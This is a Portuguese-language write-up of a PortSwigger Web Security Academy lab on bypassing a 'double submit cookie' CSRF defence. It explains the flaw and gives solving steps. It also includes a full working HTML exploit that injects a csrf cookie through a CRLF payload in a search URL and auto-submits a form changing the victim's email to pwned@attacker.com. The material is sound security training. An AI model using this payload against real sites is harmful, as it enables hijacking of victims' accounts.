# Lab 06 — CSRF Where Token Is Duplicated in Cookie

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-duplicated-in-cookie
**Categoria:** CSRF

## Objetivo

Bypass do padrão "double submit cookie" via injeção de cookie arbitrário via CRLF injection.

## Vulnerabilidade

A aplicação usa o padrão inseguro de "double submit": valida que o parâmetro `csrf` no body seja igual ao cookie `csrf`, **sem verificar** se qualquer um deles é legítimo. Um atacante pode injetar um valor arbitrário em ambos e a validação passa.

**Fluxo:**
```
Aplicação espera: cookie csrf == parâmetro csrf no body
Atacante injeta: cookie csrf=FAKE via CRLF injection
Atacante envia: parâmetro csrf=FAKE no formulário
Resultado: FAKE == FAKE → validação passa
```

## Passos para resolver

1. Interceptar requisição de mudança de e-mail — confirmar padrão double submit
2. Testar CRLF injection no endpoint de busca
3. Escolher qualquer valor para `csrf` (ex: `abc123`)
4. Montar exploit que injeta cookie `csrf=abc123` E envia parâmetro `csrf=abc123`

## Exploit / Payload

```html
<html>
  <body>
    <form id="csrfForm"
          action="https://SEU-LAB-ID.web-security-academy.net/my-account/change-email"
          method="POST">
      <input type="hidden" name="email" value="pwned@attacker.com">
      <!-- Valor falso que combinará com o cookie injetado -->
      <input type="hidden" name="csrf" value="VALOR_FALSO_123">
    </form>

    <!-- Injeta cookie csrf=VALOR_FALSO_123 via CRLF injection na busca -->
    <img src="https://SEU-LAB-ID.web-security-academy.net/?search=x%0d%0aSet-Cookie:%20csrf=VALOR_FALSO_123%3b%20SameSite=None"
         onerror="document.getElementById('csrfForm').submit()">
  </body>
</html>
```

## Por que funciona

O padrão "double submit cookie" é uma técnica de defesa CSRF que verifica se o valor do cookie `csrf` é igual ao valor do parâmetro `csrf` no corpo da requisição. A premissa incorreta é que um atacante cross-site não consegue ler ou definir cookies do domínio alvo. No entanto, a vulnerabilidade de CRLF injection no endpoint de busca permite injetar `Set-Cookie` arbitrário no domínio alvo. O atacante injeta `csrf=VALOR_FALSO_123` via CRLF, depois envia o formulário com `csrf=VALOR_FALSO_123` no body. O servidor compara os dois valores — ambos iguais — e aprova a requisição sem verificar se o token é genuíno.
